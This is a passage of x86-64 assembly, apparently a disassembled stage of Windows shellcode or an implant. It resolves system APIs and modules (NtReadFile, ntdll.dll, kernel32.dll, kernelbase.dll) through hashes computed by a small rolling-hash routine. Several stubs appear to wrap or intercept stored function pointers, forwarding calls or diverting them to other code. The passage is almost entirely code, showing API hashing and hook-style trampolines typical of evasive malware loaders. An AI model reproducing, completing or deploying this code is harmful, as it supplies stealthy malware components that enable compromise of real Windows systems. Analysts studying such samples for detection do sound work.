.L3809:
    mov qword ptr [rbx + 0x148], rax
.L3810:
    mov rcx, rax
.L3813:
    call .Ldd0
.L3818:
    mov rcx, qword ptr [rbx + 0x148]
.L381f:
    mov word ptr [rbx + 0x17c], ax
.L3826:
    call .Laf0
.L382b:
    mov r8, qword ptr [rbx + 0xd8]
.L3832:
    mov edx, 0xedc557cd   /* API hash 0xedc557cd -> NtReadFile */
.L3837:
    mov rcx, rbx
.L383a:
    mov qword ptr [rbx + 0x198], rax
.L3841:
    call .L610
.L3846:
    mov r8d, 1
.L384c:
    xor edx, edx
.L384e:
    mov qword ptr [rbx + 0x150], rax
.L3855:
    mov rcx, rax
.L3858:
    call .Ldd0
.L385d:
    mov rcx, qword ptr [rbx + 0x150]
.L3864:
    mov word ptr [rbx + 0x17e], ax
.L386b:
    call .Laf0
.L3870:
    mov r8d, 1
.L3876:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L387b:
    xor ecx, ecx
.L387d:
    mov qword ptr [rbx + 0x1a0], rax
.L3884:
    mov qword ptr [rsp + 0x30], 0
.L388d:
    mov qword ptr [rsp + 0x38], 0
.L3896:
    call .L7d0
.L389b:
    mov rcx, rax
.L389e:
    mov qword ptr [rsp + 0x38], rax
.L38a3:
    call .L3760
.L38a8:
    lea r9, [rsp + 0x30]
.L38ad:
    xor r8d, r8d
.L38b0:
    xor edx, edx
.L38b2:
    add eax, eax
.L38b4:
    mov ecx, 1
.L38b9:
    mov word ptr [rsp + 0x30], ax
.L38be:
    add eax, 2
.L38c1:
    mov word ptr [rsp + 0x32], ax
.L38c6:
    lea rax, [rbx + 0xe8]
.L38cd:
    mov qword ptr [rsp + 0x20], rax
.L38d2:
    call qword ptr [rbx + 0x140]
.L38d8:
    mov r8d, 1
.L38de:
    mov edx, 0x56c944ae   /* module-name hash 0x56c944ae -> ntdll.dll */
.L38e3:
    xor ecx, ecx
.L38e5:
    call .L7d0
.L38ea:
    mov rdx, qword ptr [rbx + 0xd8]
.L38f1:
    mov rcx, rbx
.L38f4:
    mov r8, rax
.L38f7:
    call .Le70
.L38fc:
    movzx r9d, word ptr [rbx + 0x180]
.L3904:
    test r9w, r9w
.L3908:
    jne short .L3980
.L390a:
    xor r8d, r8d
.L390d:
    xor edx, edx
.L390f:
    mov rcx, 0xffffffffffffffff
.L3916:
    call qword ptr [rbx + 0x158]
.L391c:
    mov r8d, 1
.L3922:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L3927:
    xor ecx, ecx
.L3929:
    call .L7d0
.L392e:
    mov rdx, qword ptr [rbx + 0xe0]
.L3935:
    mov rcx, rbx
.L3938:
    mov r8, rax
.L393b:
    call .Le70
.L3940:
    mov rdx, qword ptr [rbx + 0xe8]
.L3947:
    mov r8, qword ptr [rsp + 0x38]
.L394c:
    mov rcx, rbx
.L394f:
    call .Le70
.L3954:
    movzx r9d, word ptr [rbx + 0x180]
.L395c:
    test r9w, r9w
.L3960:
    jne short .L39a8
.L3962:
    xor r8d, r8d
.L3965:
    xor edx, edx
.L3967:
    mov rcx, 0xffffffffffffffff
.L396e:
    call qword ptr [rbx + 0x158]
.L3974:
    mov rbx, qword ptr [rbp - 8]
.L3978:
    leave
.L3979:
    ret
.L397a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3980:
    mov rax, qword ptr [rbx + 0x1a8]
.L3987:
    xor r8d, r8d
.L398a:
    xor edx, edx
.L398c:
    mov rcx, 0xffffffffffffffff
.L3993:
    mov qword ptr [rsp + 0x20], rax
.L3998:
    call .Lb
.L399d:
    jmp .L391c
.L39a2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L39a8:
    mov rax, qword ptr [rbx + 0x1a8]
.L39af:
    xor r8d, r8d
.L39b2:
    xor edx, edx
.L39b4:
    mov rcx, 0xffffffffffffffff
.L39bb:
    mov qword ptr [rsp + 0x20], rax
.L39c0:
    call .Lb
.L39c5:
    mov rbx, qword ptr [rbp - 8]
.L39c9:
    leave
.L39ca:
    ret
.L39cb:
    nop
.L39cc:
    nop
.L39cd:
    nop
.L39ce:
    nop
.L39cf:
    nop
.L39d0:
    mov r8d, ecx
.L39d3:
    movsx ecx, dl
.L39d6:
    add ecx, r8d
.L39d9:
    mov eax, ecx
.L39db:
    shr eax, 8
.L39de:
    add eax, ecx
.L39e0:
    mov ecx, eax
.L39e2:
    shl ecx, 7
.L39e5:
    xor eax, ecx
.L39e7:
    ret
.L39e8:
    nop
.L39e9:
    nop
.L39ea:
    nop
.L39eb:
    nop
.L39ec:
    nop
.L39ed:
    nop
.L39ee:
    nop
.L39ef:
    nop
.L39f0:
    mov r8d, ecx
.L39f3:
    movzx ecx, dl
.L39f6:
    add ecx, r8d
.L39f9:
    mov eax, ecx
.L39fb:
    shr eax, 8
.L39fe:
    add eax, ecx
.L3a00:
    mov ecx, eax
.L3a02:
    shl ecx, 7
.L3a05:
    xor eax, ecx
.L3a07:
    ret
.L3a08:
    nop
.L3a09:
    nop
.L3a0a:
    nop
.L3a0b:
    nop
.L3a0c:
    nop
.L3a0d:
    nop
.L3a0e:
    nop
.L3a0f:
    nop
.L3a10:
    push rbp
.L3a11:
    mov rbp, rsp
.L3a14:
    push r13
.L3a16:
    mov r13, r8
.L3a19:
    push r12
.L3a1b:
    mov r12, rdx
.L3a1e:
    push rdi
.L3a1f:
    push rsi
.L3a20:
    mov rsi, r9
.L3a23:
    push rbx
.L3a24:
    mov rbx, rcx
.L3a27:
    and rsp, 0xfffffffffffffff0
.L3a2b:
    sub rsp, 0xb0
.L3a32:
    mov rax, qword ptr [rcx + 0x128]
.L3a39:
    mov rdi, qword ptr [rbp + 0x30]
.L3a3d:
    mov qword ptr [rsp + 0x60], rdx
.L3a42:
    lea rdx, [rsp + 0x50]
.L3a47:
    mov qword ptr [rsp + 0x50], rax
.L3a4c:
    mov eax, dword ptr [rbp + 0x38]
.L3a4f:
    mov qword ptr [rsp + 0x68], r8
.L3a54:
    lea r8, [rsp + 0x4c]
.L3a59:
    mov qword ptr [rsp + 0x80], rax
.L3a61:
    mov eax, dword ptr [rbp + 0x40]
.L3a64:
    mov dword ptr [rsp + 0x4c], 0
.L3a6c:
    mov qword ptr [rsp + 0x58], 6
.L3a75:
    mov qword ptr [rsp + 0x70], r9
.L3a7a:
    mov qword ptr [rsp + 0x78], rdi
.L3a7f:
    mov qword ptr [rsp + 0x88], rax
.L3a87:
    call .L13c0
.L3a8c:
    mov edx, dword ptr [rsp + 0x4c]
.L3a90:
    test edx, edx
.L3a92:
    jne short .L3ac0
.L3a94:
    movzx eax, word ptr [rbx + 0x178]
.L3a9b:
    test ax, ax
.L3a9e:
    jne short .L3ad0
.L3aa0:
    mov eax, dword ptr [rbp + 0x40]
.L3aa3:
    mov r9, rdi
.L3aa6:
    mov r8, rsi
.L3aa9:
    mov rdx, r13
.L3aac:
    mov rcx, r12
.L3aaf:
    mov dword ptr [rsp + 0x28], eax
.L3ab3:
    mov eax, dword ptr [rbp + 0x38]
.L3ab6:
    mov dword ptr [rsp + 0x20], eax
.L3aba:
    call qword ptr [rbx + 0x128]
.L3ac0:
    lea rsp, [rbp - 0x28]
.L3ac4:
    pop rbx
.L3ac5:
    pop rsi
.L3ac6:
    pop rdi
.L3ac7:
    pop r12
.L3ac9:
    pop r13
.L3acb:
    pop rbp
.L3acc:
    ret
.L3acd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3ad0:
    mov dword ptr [rsp + 0x30], eax
.L3ad4:
    mov eax, dword ptr [rbp + 0x40]
.L3ad7:
    mov r9, rdi
.L3ada:
    mov r8, rsi
.L3add:
    mov rdx, qword ptr [rbx + 0x188]
.L3ae4:
    mov rcx, r12
.L3ae7:
    mov dword ptr [rsp + 0x28], eax
.L3aeb:
    mov eax, dword ptr [rbp + 0x38]
.L3aee:
    mov qword ptr [rsp + 0x38], rdx
.L3af3:
    mov rdx, r13
.L3af6:
    mov dword ptr [rsp + 0x20], eax
.L3afa:
    call .L9
.L3aff:
    lea rsp, [rbp - 0x28]
.L3b03:
    pop rbx
.L3b04:
    pop rsi
.L3b05:
    pop rdi
.L3b06:
    pop r12
.L3b08:
    pop r13
.L3b0a:
    pop rbp
.L3b0b:
    ret
.L3b0c:
    nop
.L3b0d:
    nop
.L3b0e:
    nop
.L3b0f:
    nop
.L3b10:
    push rbp
.L3b11:
    mov rbp, rsp
.L3b14:
    push r13
.L3b16:
    mov r13d, r8d
.L3b19:
    push r12
.L3b1b:
    mov r12, rdx
.L3b1e:
    push rdi
.L3b1f:
    push rsi
.L3b20:
    mov rsi, r9
.L3b23:
    push rbx
.L3b24:
    mov rbx, rcx
.L3b27:
    and rsp, 0xfffffffffffffff0
.L3b2b:
    sub rsp, 0xb0
.L3b32:
    mov rax, qword ptr [rcx + 0x148]
.L3b39:
    mov rdi, qword ptr [rbp + 0x30]
.L3b3d:
    mov qword ptr [rsp + 0x60], rdx
.L3b42:
    lea rdx, [rsp + 0x50]
.L3b47:
    mov qword ptr [rsp + 0x50], rax
.L3b4c:
    mov eax, r8d
.L3b4f:
    lea r8, [rsp + 0x4c]
.L3b54:
    mov qword ptr [rsp + 0x68], rax
.L3b59:
    mov eax, dword ptr [rbp + 0x38]
.L3b5c:
    mov dword ptr [rsp + 0x4c], 0
.L3b64:
    mov qword ptr [rsp + 0x80], rax
.L3b6c:
    mov eax, dword ptr [rbp + 0x40]
.L3b6f:
    mov qword ptr [rsp + 0x58], 6
.L3b78:
    mov qword ptr [rsp + 0x70], r9
.L3b7d:
    mov qword ptr [rsp + 0x78], rdi
.L3b82:
    mov qword ptr [rsp + 0x88], rax
.L3b8a:
    call .L13c0
.L3b8f:
    mov edx, dword ptr [rsp + 0x4c]
.L3b93:
    test edx, edx
.L3b95:
    jne short .L3bc3
.L3b97:
    movzx eax, word ptr [rbx + 0x17c]
.L3b9e:
    test ax, ax
.L3ba1:
    jne short .L3bd0
.L3ba3:
    mov eax, dword ptr [rbp + 0x40]
.L3ba6:
    mov r9, rdi
.L3ba9:
    mov r8, rsi
.L3bac:
    mov edx, r13d
.L3baf:
    mov rcx, r12
.L3bb2:
    mov dword ptr [rsp + 0x28], eax
.L3bb6:
    mov eax, dword ptr [rbp + 0x38]
.L3bb9:
    mov dword ptr [rsp + 0x20], eax
.L3bbd:
    call qword ptr [rbx + 0x148]
.L3bc3:
    lea rsp, [rbp - 0x28]
.L3bc7:
    pop rbx
.L3bc8:
    pop rsi
.L3bc9:
    pop rdi
.L3bca:
    pop r12
.L3bcc:
    pop r13
.L3bce:
    pop rbp
.L3bcf:
    ret
.L3bd0:
    mov dword ptr [rsp + 0x30], eax
.L3bd4:
    mov eax, dword ptr [rbp + 0x40]
.L3bd7:
    mov r9, rdi
.L3bda:
    mov r8, rsi
.L3bdd:
    mov rdx, qword ptr [rbx + 0x198]
.L3be4:
    mov rcx, r12
.L3be7:
    mov dword ptr [rsp + 0x28], eax
.L3beb:
    mov eax, dword ptr [rbp + 0x38]
.L3bee:
    mov qword ptr [rsp + 0x38], rdx
.L3bf3:
    mov edx, r13d
.L3bf6:
    mov dword ptr [rsp + 0x20], eax
.L3bfa:
    call .L11
.L3bff:
    lea rsp, [rbp - 0x28]
.L3c03:
    pop rbx
.L3c04:
    pop rsi
.L3c05:
    pop rdi
.L3c06:
    pop r12
.L3c08:
    pop r13
.L3c0a:
    pop rbp
.L3c0b:
    ret
.L3c0c:
    nop
.L3c0d:
    nop
.L3c0e:
    nop
.L3c0f:
    nop
.L3c10:
    push rbp
.L3c11:
    mov rbp, rsp
.L3c14:
    push r13
.L3c16:
    mov r13, r8
.L3c19:
    push r12
.L3c1b:
    mov r12, rdx
.L3c1e:
    push rdi
.L3c1f:
    push rsi
.L3c20:
    mov rsi, r9
.L3c23:
    push rbx
.L3c24:
    mov rbx, rcx
.L3c27:
    and rsp, 0xfffffffffffffff0
.L3c2b:
    sub rsp, 0xb0
.L3c32:
    mov rax, qword ptr [rcx + 0x130]
.L3c39:
    mov rdi, qword ptr [rbp + 0x38]
.L3c3d:
    mov qword ptr [rsp + 0x60], rdx
.L3c42:
    lea rdx, [rsp + 0x50]
.L3c47:
    mov qword ptr [rsp + 0x50], rax
.L3c4c:
    mov eax, dword ptr [rbp + 0x30]
.L3c4f:
    mov qword ptr [rsp + 0x68], r8
.L3c54:
    lea r8, [rsp + 0x4c]
.L3c59:
    mov dword ptr [rsp + 0x4c], 0
.L3c61:
    mov qword ptr [rsp + 0x58], 5
.L3c6a:
    mov qword ptr [rsp + 0x70], r9
.L3c6f:
    mov qword ptr [rsp + 0x78], rax
.L3c74:
    mov qword ptr [rsp + 0x80], rdi
.L3c7c:
    call .L13c0
.L3c81:
    mov edx, dword ptr [rsp + 0x4c]
.L3c85:
    test edx, edx
.L3c87:
    jne short .L3cad
.L3c89:
    movzx eax, word ptr [rbx + 0x17a]
.L3c90:
    test ax, ax
.L3c93:
    jne short .L3cc0
.L3c95:
    mov qword ptr [rsp + 0x20], rdi
.L3c9a:
    mov r9d, dword ptr [rbp + 0x30]
.L3c9e:
    mov r8, rsi
.L3ca1:
    mov rdx, r13
.L3ca4:
    mov rcx, r12
.L3ca7:
    call qword ptr [rbx + 0x130]
.L3cad:
    lea rsp, [rbp - 0x28]
.L3cb1:
    pop rbx
.L3cb2:
    pop rsi
.L3cb3:
    pop rdi
.L3cb4:
    pop r12
.L3cb6:
    pop r13
.L3cb8:
    pop rbp
.L3cb9:
    ret
.L3cba:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3cc0:
    mov qword ptr [rsp + 0x20], rdi
.L3cc5:
    mov r9d, dword ptr [rbp + 0x30]
.L3cc9:
    mov r8, rsi
.L3ccc:
    mov rcx, r12
.L3ccf:
    mov rdx, qword ptr [rbx + 0x190]
.L3cd6:
    mov dword ptr [rsp + 0x28], eax
.L3cda:
    mov qword ptr [rsp + 0x30], rdx
.L3cdf:
    mov rdx, r13
.L3ce2:
    call .Ld
.L3ce7:
    lea rsp, [rbp - 0x28]
.L3ceb:
    pop rbx
.L3cec:
    pop rsi
.L3ced:
    pop rdi
.L3cee:
    pop r12
.L3cf0:
    pop r13
.L3cf2:
    pop rbp
.L3cf3:
    ret
.L3cf4:
    nop
.L3cf5:
    nop
.L3cf6:
    nop
.L3cf7:
    nop
.L3cf8:
    nop
.L3cf9:
    nop
.L3cfa:
    nop
.L3cfb:
    nop
.L3cfc:
    nop
.L3cfd:
    nop
.L3cfe:
    nop
.L3cff:
    nop
.L3d00:
    sub rsp, 0x48
.L3d04:
    movzx eax, word ptr [rcx + 0x1b8]
.L3d0b:
    mov r10, rdx
.L3d0e:
    mov edx, r8d
.L3d11:
    mov r11, qword ptr [rsp + 0x78]
.L3d16:
    mov r8, r9
.L3d19:
    mov r9d, dword ptr [rsp + 0x70]
.L3d1e:
    test ax, ax
.L3d21:
    jne short .L3d40
.L3d23:
    mov qword ptr [rsp + 0x70], r11
.L3d28:
    mov rax, qword ptr [rcx + 0x1b0]
.L3d2f:
    mov rcx, r10
.L3d32:
    add rsp, 0x48
.L3d36:
    jmp rax
.L3d38:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3d40:
    mov rcx, qword ptr [rcx + 0x1c0]
.L3d47:
    mov dword ptr [rsp + 0x28], eax
.L3d4b:
    mov qword ptr [rsp + 0x20], r11
.L3d50:
    mov qword ptr [rsp + 0x30], rcx
.L3d55:
    mov rcx, r10
.L3d58:
    call .Lf
.L3d5d:
    add rsp, 0x48
.L3d61:
    ret
.L3d62:
    nop
.L3d63:
    nop
.L3d64:
    nop
.L3d65:
    nop
.L3d66:
    nop
.L3d67:
    nop
.L3d68:
    nop
.L3d69:
    nop
.L3d6a:
    nop
.L3d6b:
    nop
.L3d6c:
    nop
.L3d6d:
    nop
.L3d6e:
    nop
.L3d6f:
    nop
.L3d70:
    push rbp
.L3d71:
    mov rbp, rsp
.L3d74:
    push r15
.L3d76:
    push r14
.L3d78:
    push r13
.L3d7a:
    mov r13, r8
.L3d7d:
    push r12
.L3d7f:
    mov r12, rdx
.L3d82:
    push rdi
.L3d83:
    mov rdi, r9
.L3d86:
    push rsi
.L3d87:
    push rbx
.L3d88:
    mov rbx, rcx
.L3d8b:
    and rsp, 0xfffffffffffffff0
.L3d8f:
    sub rsp, 0xd0
.L3d96:
    mov rsi, qword ptr [rbp + 0x30]
.L3d9a:
    mov r14, qword ptr [rbp + 0x50]
.L3d9e:
    mov rax, qword ptr [rcx + 0x150]
.L3da5:
    mov r15, qword ptr [rbp + 0x58]
.L3da9:
    mov qword ptr [rsp + 0x80], rdx
.L3db1:
    lea rdx, [rsp + 0x70]
.L3db6:
    mov qword ptr [rsp + 0x88], r8
.L3dbe:
    lea r8, [rsp + 0x6c]
.L3dc3:
    mov qword ptr [rsp + 0x70], rax
.L3dc8:
    mov rax, qword ptr [rbp + 0x38]
.L3dcc:
    mov dword ptr [rsp + 0x6c], 0
.L3dd4:
    mov qword ptr [rsp + 0xa0], rax
.L3ddc:
    mov rax, qword ptr [rbp + 0x40]
.L3de0:
    mov qword ptr [rsp + 0x78], 9
.L3de9:
    mov qword ptr [rsp + 0xa8], rax
.L3df1:
    mov eax, dword ptr [rbp + 0x48]
.L3df4:
    mov qword ptr [rsp + 0x90], r9
.L3dfc:
    mov qword ptr [rsp + 0x98], rsi
.L3e04:
    mov qword ptr [rsp + 0xb0], rax
.L3e0c:
    mov qword ptr [rsp + 0xb8], r14
.L3e14:
    mov qword ptr [rsp + 0xc0], r15
.L3e1c:
    call .L13c0
.L3e21:
    mov edx, dword ptr [rsp + 0x6c]
.L3e25:
    test edx, edx
.L3e27:
    jne short .L3e6a
.L3e29:
    movzx eax, word ptr [rbx + 0x17e]
.L3e30:
    test ax, ax
.L3e33:
    jne short .L3e80
.L3e35:
    mov eax, dword ptr [rbp + 0x48]
.L3e38:
    mov qword ptr [rsp + 0x40], r15
.L3e3d:
    mov r9, rsi
.L3e40:
    mov r8, rdi
.L3e43:
    mov qword ptr [rsp + 0x38], r14
.L3e48:
    mov rdx, r13
.L3e4b:
    mov rcx, r12
.L3e4e:
    mov dword ptr [rsp + 0x30], eax
.L3e52:
    mov rax, qword ptr [rbp + 0x40]
.L3e56:
    mov qword ptr [rsp + 0x28], rax
.L3e5b:
    mov rax, qword ptr [rbp + 0x38]
.L3e5f:
    mov qword ptr [rsp + 0x20], rax
.L3e64:
    call qword ptr [rbx + 0x150]
.L3e6a:
    lea rsp, [rbp - 0x38]
.L3e6e:
    pop rbx
.L3e6f:
    pop rsi
.L3e70:
    pop rdi
.L3e71:
    pop r12
.L3e73:
    pop r13
.L3e75:
    pop r14
.L3e77:
    pop r15
.L3e79:
    pop rbp
.L3e7a:
    ret
.L3e7b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3e80:
    mov dword ptr [rsp + 0x48], eax
.L3e84:
    mov eax, dword ptr [rbp + 0x48]
.L3e87:
    mov r9, rsi
.L3e8a:
    mov r8, rdi
.L3e8d:
    mov rdx, qword ptr [rbx + 0x1a0]
.L3e94:
    mov qword ptr [rsp + 0x40], r15
.L3e99:
    mov rcx, r12
.L3e9c:
    mov dword ptr [rsp + 0x30], eax
.L3ea0:
    mov rax, qword ptr [rbp + 0x40]
.L3ea4:
    mov qword ptr [rsp + 0x50], rdx
.L3ea9:
    mov rdx, r13
.L3eac:
    mov qword ptr [rsp + 0x28], rax
.L3eb1:
    mov rax, qword ptr [rbp + 0x38]
.L3eb5:
    mov qword ptr [rsp + 0x38], r14
.L3eba:
    mov qword ptr [rsp + 0x20], rax
.L3ebf:
    call .L13
.L3ec4:
    jmp short .L3e6a
.L3ec6:
    nop
.L3ec7:
    nop
.L3ec8:
    nop
.L3ec9:
    nop
.L3eca:
    nop
.L3ecb:
    nop
.L3ecc:
    nop
.L3ecd:
    nop
.L3ece:
    nop
.L3ecf:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
